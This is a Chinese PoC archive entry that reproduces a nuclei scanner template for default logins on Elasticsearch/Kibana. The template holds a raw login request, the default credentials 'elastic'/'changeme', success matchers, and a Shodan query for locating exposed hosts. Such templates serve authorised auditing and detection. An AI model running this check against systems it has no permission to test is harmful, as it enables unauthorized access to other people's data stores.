---
title: 'elasticsearch-default-login: ElasticSearch - Default Login'
cve: ''
severity: 高危
type: ''
vendor: elastic
product: ElasticSearch
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/elasticsearch/elasticsearch-default-login.yaml
biupoc_url: https://poc.biu.life/ti/4eocOjoNLPQUrL9hVwjvpOnG0a_nwJhJxzMG9diXmXtc3gyHeXKZGDzeDOKCQvCxnRWERplCEO2eRb5OqJEwUJcGWb4
references:
- https://github.com/runZeroInc/nuclei-templates/blob/main/http/default-logins/elasticsearch/elasticsearch-default-login.yaml
- https://docs.escape.tech/documentation/reference/vulnerabilities/elasticsearch_default_login/
- https://github.com/projectdiscovery/nuclei-templates/issues/7721
- https://www.alibabacloud.com/blog/what-is-the-default-username-and-password-for-elasticsearch_599610
- https://stackoverflow.com/questions/46627979/what-is-the-default-user-and-password-for-elasticsearch
- https://discuss.elastic.co/t/default-username-and-password-for-elasticsearch-7-15/287235
- https://docs.elastic.co/docs/deploy-manage/users-roles/cluster-or-deployment-auth/built-in-users
- https://www.datasunrise.com/knowledge-center/elasticsearch-default-username/
---

# elasticsearch-default-login: ElasticSearch - Default Login

> 数据来源：[BiuPoC](https://poc.biu.life/ti/4eocOjoNLPQUrL9hVwjvpOnG0a_nwJhJxzMG9diXmXtc3gyHeXKZGDzeDOKCQvCxnRWERplCEO2eRb5OqJEwUJcGWb4) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：ElasticSearch
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Elasticsearch default credentials were discovered.

## PoC

```yaml
id: elasticsearch-default-login

info:
  name: ElasticSearch - Default Login
  author: Mohammad Reza Omrani | @omranisecurity
  severity: high
  description: |
    Elasticsearch default credentials were discovered.
  reference:
    - https://www.alibabacloud.com/blog/what-is-the-default-username-and-password-for-elasticsearch_599610
    - https://www.elastic.co/guide/en/elasticsearch/reference/current/built-in-users.html
  classification:
    cpe: cpe:2.3:a:elastic:elasticsearch:*:*:*:*:*:*:*:*
  metadata:
    verified: true
    max-request: 1
    vendor: elastic
    product: elasticsearch
    shodan-query: http.title:"Elastic" || http.favicon.hash:1328449667
  tags: default-login,elasticsearch,vuln

http:
  - raw:
      - |
        POST /internal/security/login HTTP/1.1
        Host: {{Hostname}}
        User-Agent: Mozilla/5.0 (Windows; Windows NT 10.1; Win64; x64; en-US) Gecko/20100101 Firefox/49.5
        Referer: {{RootURL}}/login
        Content-Type: application/json
        kbn-version: 8.8.2
        x-kbn-context: %7B%22name%22%3A%22security_login%22%2C%22url%22%3A%22%2Flogin%22%7D
        Origin: {{RootURL}}

        {"providerType":"basic","providerName":"basic","currentURL":"{{BaseURL}}/login","params":{"username":"{{username}}","password":"{{password}}" }}

    payloads:
      username:
        - elastic
      password:
        - changeme
    attack: pitchfork

    matchers-condition: and
    matchers:
      - type: word
        part: header
        words:
          - 'Set-Cookie: sid='
          - 'kbn-license-sig:'
        condition: and
        case-insensitive: true

      - type: status
        status:
          - 200
# digest: 4b0a00483046022100ce0a7ef6aa24cd181e25afcdc55bc8eef119d0d1f7bb446c0db55442ef3d7a99022100c3091175dc28697ba16a46782a27045d0ccc966ecf02ed9ac7a25add531d9696:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_elasticsearch-default-login-elasticsearch-default-login.yaml`](../../pocs/2025/2025_elasticsearch-default-login-elasticsearch-default-login.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/elasticsearch/elasticsearch-default-login.yaml
- https://github.com/runZeroInc/nuclei-templates/blob/main/http/default-logins/elasticsearch/elasticsearch-default-login.yaml
- https://docs.escape.tech/documentation/reference/vulnerabilities/elasticsearch_default_login/
- https://github.com/projectdiscovery/nuclei-templates/issues/7721
- https://www.alibabacloud.com/blog/what-is-the-default-username-and-password-for-elasticsearch_599610
- https://stackoverflow.com/questions/46627979/what-is-the-default-user-and-password-for-elasticsearch
- https://discuss.elastic.co/t/default-username-and-password-for-elasticsearch-7-15/287235
- https://docs.elastic.co/docs/deploy-manage/users-roles/cluster-or-deployment-auth/built-in-users
- https://www.datasunrise.com/knowledge-center/elasticsearch-default-username/
